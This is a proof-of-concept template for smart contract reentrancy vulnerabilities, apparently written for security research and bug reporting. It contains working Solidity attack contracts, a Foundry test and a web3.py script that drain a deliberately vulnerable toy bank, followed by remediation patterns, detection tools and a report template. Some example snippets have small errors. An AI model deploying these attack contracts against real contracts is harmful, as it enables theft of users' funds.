# Smart Contract Reentrancy Attack PoC Template

## Vulnerability Overview

**Vulnerability Type:** Reentrancy Attack  
**Severity:** Critical  
**CVSS 3.1 Score:** 9.8 (Critical)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  
**SWC:** SWC-107 (Reentrancy)  
**CWE:** CWE-841 (Improper Enforcement of Behavioral Workflow)

## Description

Reentrancy attacks occur when an external call to an untrusted contract allows that contract to recursively call back into the original function before the first invocation completes. This can lead to fund drainage, state corruption, and complete contract compromise.

## Classic Reentrancy Pattern

### Vulnerable Contract

```solidity
// VULNERABLE CONTRACT
contract VulnerableBank {
    mapping(address => uint256) public balances;
    
    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }
    
    // VULNERABLE: External call before state update
    function withdraw(uint256 _amount) public {
        require(balances[msg.sender] >= _amount, "Insufficient balance");
        
        // DANGER: External call BEFORE state update
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success, "Transfer failed");
        
        // State update happens too late!
        balances[msg.sender] -= _amount;
    }
    
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

### Attack Contract

```solidity
// ATTACK CONTRACT
contract ReentrancyAttacker {
    VulnerableBank public vulnerableBank;
    uint256 public constant ATTACK_AMOUNT = 1 ether;
    
    constructor(address _vulnerableBankAddress) {
        vulnerableBank = VulnerableBank(_vulnerableBankAddress);
    }
    
    // Step 1: Deposit initial funds
    function deposit() public payable {
        require(msg.value >= ATTACK_AMOUNT, "Need at least 1 ETH");
        vulnerableBank.deposit{value: ATTACK_AMOUNT}();
    }
    
    // Step 2: Trigger the attack
    function attack() public {
        vulnerableBank.withdraw(ATTACK_AMOUNT);
    }
    
    // Step 3: Fallback function - reenters withdraw()
    fallback() external payable {
        if (address(vulnerableBank).balance >= ATTACK_AMOUNT) {
            // Reenter withdraw() before state is updated!
            vulnerableBank.withdraw(ATTACK_AMOUNT);
        }
    }
    
    // Step 4: Collect stolen funds
    function collectStolenFunds() public {
        payable(msg.sender).transfer(address(this).balance);
    }
}
```

## Attack Execution Flow

```
1. Attacker deploys ReentrancyAttacker contract
2. Attacker deposits 1 ETH via deposit()
   → VulnerableBank.balances[attacker] = 1 ETH

3. Attacker calls attack()
   → Calls VulnerableBank.withdraw(1 ETH)
   
4. VulnerableBank.withdraw() executes:
   → Check: balances[attacker] >= 1 ETH ✓
   → External call: attacker.call{value: 1 ETH}("")
   
5. Attacker's fallback() executes:
   → Recursively calls VulnerableBank.withdraw(1 ETH)
   
6. Second VulnerableBank.withdraw() executes:
   → Check: balances[attacker] >= 1 ETH ✓ (still!)
   → External call: attacker.call{value: 1 ETH}("")
   
7. Loop continues until contract is drained!

8. Finally, state updates happen (too late):
   → balances[attacker] -= 1 ETH (multiple times)
```

## Advanced Reentrancy Variants

### 1. Cross-Function Reentrancy

```solidity
// VULNERABLE
contract CrossFunctionVulnerable {
    mapping(address => uint256) public balances;
    
    function withdraw() public {
        uint256 amount = balances[msg.sender];
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;  // Too late!
    }
    
    // Different function, same storage
    function transfer(address to, uint256 amount) public {
        require(balances[msg.sender] >= amount);
        balances[msg.sender] -= amount;
        balances[to] += amount;
    }
}

// ATTACK
contract CrossFunctionAttack {
    CrossFunctionVulnerable target;
    address accomplice;
    
    fallback() external payable {
        // While withdraw() is pending, call transfer()
        target.transfer(accomplice, target.balances(address(this)));
    }
}
```

### 2. Read-Only Reentrancy

```solidity
// VULNERABLE
contract PriceOracle {
    uint256 public totalSupply;
    uint256 public totalValue;
    
    function getPricePerToken() public view returns (uint256) {
        return totalValue / totalSupply;
    }
    
    function withdraw() public {
        uint256 amount = balances[msg.sender];
        
        // External call changes state
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
        
        totalValue -= amount;  // State update after call
        balances[msg.sender] = 0;
    }
}

contract DependentContract {
    PriceOracle oracle;
    
    function buyTokens() public payable {
        // Uses oracle price
        uint256 price = oracle.getPricePerToken();
        uint256 tokens = msg.value / price;
        
        // Vulnerable to manipulation during reentrancy
    }
}

// ATTACK
contract ReadOnlyReentrancyAttack {
    PriceOracle oracle;
    DependentContract dependent;
    
    fallback() external payable {
        // During withdraw(), totalValue hasn't updated yet
        // Price is artificially high!
        dependent.buyTokens{value: msg.value}();
    }
}
```

### 3. ERC-777 Token Reentrancy

```solidity
// VULNERABLE to ERC-777 hooks
contract TokenVault {
    IERC777 public token;
    mapping(address => uint256) public balances;
    
    function withdraw(uint256 amount) public {
        require(balances[msg.sender] >= amount);
        
        // DANGER: ERC-777 calls tokensToSend hook
        token.send(msg.sender, amount, "");
        
        // State update too late
        balances[msg.sender] -= amount;
    }
}

// ATTACK via ERC-777 hooks
contract ERC777ReentrancyAttack is IERC777Sender {
    TokenVault vault;
    
    function tokensToSend(
        address,
        address,
        address,
        uint256,
        bytes calldata,
        bytes calldata
    ) external {
        // Reenter during token transfer
        vault.withdraw(1 ether);
    }
}
```

## Complete PoC with Foundry

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

contract VulnerableBank {
    mapping(address => uint256) public balances;
    
    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }
    
    function withdraw(uint256 _amount) public {
        require(balances[msg.sender] >= _amount);
        
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success);
        
        balances[msg.sender] -= _amount;
    }
    
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

contract ReentrancyAttacker {
    VulnerableBank public bank;
    uint256 public withdrawAmount = 1 ether;
    
    constructor(VulnerableBank _bank) {
        bank = _bank;
    }
    
    function attack() public payable {
        require(msg.value >= withdrawAmount);
        bank.deposit{value: withdrawAmount}();
        bank.withdraw(withdrawAmount);
    }
    
    fallback() external payable {
        if (address(bank).balance >= withdrawAmount) {
            bank.withdraw(withdrawAmount);
        }
    }
    
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

contract ReentrancyTest is Test {
    VulnerableBank bank;
    ReentrancyAttacker attacker;
    
    address victim1 = address(0x1);
    address victim2 = address(0x2);
    address attackerAddr = address(0x3);
    
    function setUp() public {
        bank = new VulnerableBank();
        attacker = new ReentrancyAttacker(bank);
        
        // Victims deposit funds
        vm.deal(victim1, 10 ether);
        vm.prank(victim1);
        bank.deposit{value: 5 ether}();
        
        vm.deal(victim2, 10 ether);
        vm.prank(victim2);
        bank.deposit{value: 5 ether}();
        
        // Bank now has 10 ETH
        assertEq(bank.getBalance(), 10 ether);
    }
    
    function testReentrancyAttack() public {
        uint256 bankBalanceBefore = bank.getBalance();
        console.log("Bank balance before attack:", bankBalanceBefore);
        
        // Attacker starts with 1 ETH
        vm.deal(attackerAddr, 1 ether);
        
        // Execute attack
        vm.prank(attackerAddr);
        attacker.attack{value: 1 ether}();
        
        uint256 bankBalanceAfter = bank.getBalance();
        uint256 attackerBalance = attacker.getBalance();
        
        console.log("Bank balance after attack:", bankBalanceAfter);
        console.log("Attacker balance after attack:", attackerBalance);
        
        // Attacker drained the bank!
        assertEq(bankBalanceAfter, 0);
        assertGt(attackerBalance, 1 ether);
    }
}
```

## Running the PoC

```bash
# Install Foundry
curl -L https://foundry.paradigm.xyz | bash
foundryup

# Create project
forge init reentrancy-poc
cd reentrancy-poc

# Save contract as test/Reentrancy.t.sol

# Run test
forge test -vvv

# Expected output:
# Bank balance before attack: 10000000000000000000
# Bank balance after attack: 0
# Attacker balance after attack: 11000000000000000000
# Test result: ok. 1 passed
```

## Web3.py Exploitation Script

```python
from web3 import Web3
import json

w3 = Web3(Web3.HTTPProvider('http://localhost:8545'))

# Deploy vulnerable contract
vulnerable_abi = [...]  # Load ABI
vulnerable_bytecode = "0x..."

VulnerableContract = w3.eth.contract(abi=vulnerable_abi, bytecode=vulnerable_bytecode)

# Deploy
tx_hash = VulnerableContract.constructor().transact({'from': w3.eth.accounts[0]})
tx_receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
vulnerable_address = tx_receipt.contractAddress

print(f"Vulnerable contract deployed at: {vulnerable_address}")

# Deploy attacker contract
attacker_abi = [...]
attacker_bytecode = "0x..."

AttackerContract = w3.eth.contract(abi=attacker_abi, bytecode=attacker_bytecode)

tx_hash = AttackerContract.constructor(vulnerable_address).transact({'from': w3.eth.accounts[1]})
tx_receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
attacker_address = tx_receipt.contractAddress

print(f"Attacker contract deployed at: {attacker_address}")

# Victim deposits
vulnerable = w3.eth.contract(address=vulnerable_address, abi=vulnerable_abi)
tx_hash = vulnerable.functions.deposit().transact({
    'from': w3.eth.accounts[2],
    'value': w3.to_wei(5, 'ether')
})
w3.eth.wait_for_transaction_receipt(tx_hash)

print(f"Vulnerable contract balance: {w3.eth.get_balance(vulnerable_address)}")

# Execute attack
attacker = w3.eth.contract(address=attacker_address, abi=attacker_abi)
tx_hash = attacker.functions.attack().transact({
    'from': w3.eth.accounts[1],
    'value': w3.to_wei(1, 'ether')
})
tx_receipt = w3.eth.wait_for_transaction_receipt(tx_hash)

print(f"Attack executed! Tx: {tx_hash.hex()}")
print(f"Vulnerable contract balance after: {w3.eth.get_balance(vulnerable_address)}")
print(f"Attacker contract balance: {w3.eth.get_balance(attacker_address)}")
```

## Impact Assessment

**Financial Impact:** Critical - Complete fund drainage  
**Confidentiality:** Low - No data leaked  
**Integrity:** Critical - State corruption  
**Availability:** High - Contract unusable after attack

**Real-World Examples:**
- The DAO Hack (2016): $60M stolen
- Cream Finance (2021): $130M stolen
- Fei Protocol (2022): $80M stolen

## Remediation

### 1. Checks-Effects-Interactions Pattern

```solidity
// SECURE
function withdraw(uint256 _amount) public {
    // Checks
    require(balances[msg.sender] >= _amount, "Insufficient balance");
    
    // Effects (update state FIRST)
    balances[msg.sender] -= _amount;
    
    // Interactions (external calls LAST)
    (bool success, ) = msg.sender.call{value: _amount}("");
    require(success, "Transfer failed");
}
```

### 2. ReentrancyGuard Modifier

```solidity
// OpenZeppelin ReentrancyGuard
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract SecureBank is ReentrancyGuard {
    mapping(address => uint256) public balances;
    
    function withdraw(uint256 _amount) public nonReentrant {
        require(balances[msg.sender] >= _amount);
        
        (bool success, ) = msg.sender.call{value: _amount}("");
        require(success);
        
        balances[msg.sender] -= _amount;
    }
}
```

### 3. Pull Over Push Pattern

```solidity
// SECURE: Pull pattern
contract PullPayment {
    mapping(address => uint256) public pendingWithdrawals;
    
    function allowWithdrawal(address user, uint256 amount) internal {
        pendingWithdrawals[user] += amount;
    }
    
    function withdraw() public {
        uint256 amount = pendingWithdrawals[msg.sender];
        require(amount > 0);
        
        pendingWithdrawals[msg.sender] = 0;  // Update first
        
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
    }
}
```

### 4. Use transfer() or send() (Gas Limit)

```solidity
// Lower risk (but not foolproof)
function withdraw(uint256 _amount) public {
    require(balances[msg.sender] >= _amount);
    
    balances[msg.sender] -= _amount;
    
    // Only forwards 2300 gas (not enough for reentrancy)
    payable(msg.sender).transfer(_amount);
}

// Note: After EIP-1884, this may break!
```

## Detection Tools

```bash
# Slither (static analysis)
slither VulnerableBank.sol --detect reentrancy-eth

# Mythril (symbolic execution)
myth analyze VulnerableBank.sol

# Echidna (fuzzing)
echidna-test VulnerableBank.sol --contract VulnerableBank

# Manticore (symbolic execution)
manticore VulnerableBank.sol
```

## References

- **SWC-107:** https://swcregistry.io/docs/SWC-107
- **The DAO Hack:** https://hackingdistributed.com/2016/06/18/analysis-of-the-dao-exploit/
- **OpenZeppelin ReentrancyGuard:** https://docs.openzeppelin.com/contracts/4.x/api/security#ReentrancyGuard
- **Checks-Effects-Interactions:** https://docs.soliditylang.org/en/latest/security-considerations.html

## Report Template

```markdown
**Title:** Critical Reentrancy Vulnerability Allows Complete Fund Drainage

**Severity:** Critical (CVSS 9.8)

**Contract:** 0xCONTRACT_ADDRESS

**Description:**
The withdraw() function makes an external call before updating the user's
balance, allowing reentrancy attacks that can drain all contract funds.

**Vulnerable Code:**
```solidity
function withdraw(uint256 _amount) public {
    require(balances[msg.sender] >= _amount);
    (bool success, ) = msg.sender.call{value: _amount}("");  // BEFORE state update
    require(success);
    balances[msg.sender] -= _amount;  // TOO LATE
}
```

**Impact:**
- Complete fund drainage possible
- Estimated loss: $[TOTAL_CONTRACT_VALUE]
- Affects all depositors

**Proof of Concept:**
[Include Solidity attack contract + Foundry test]

**Remediation:**
1. Apply Checks-Effects-Interactions pattern
2. Add ReentrancyGuard modifier
3. Update state before external calls
4. Consider pull payment pattern
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
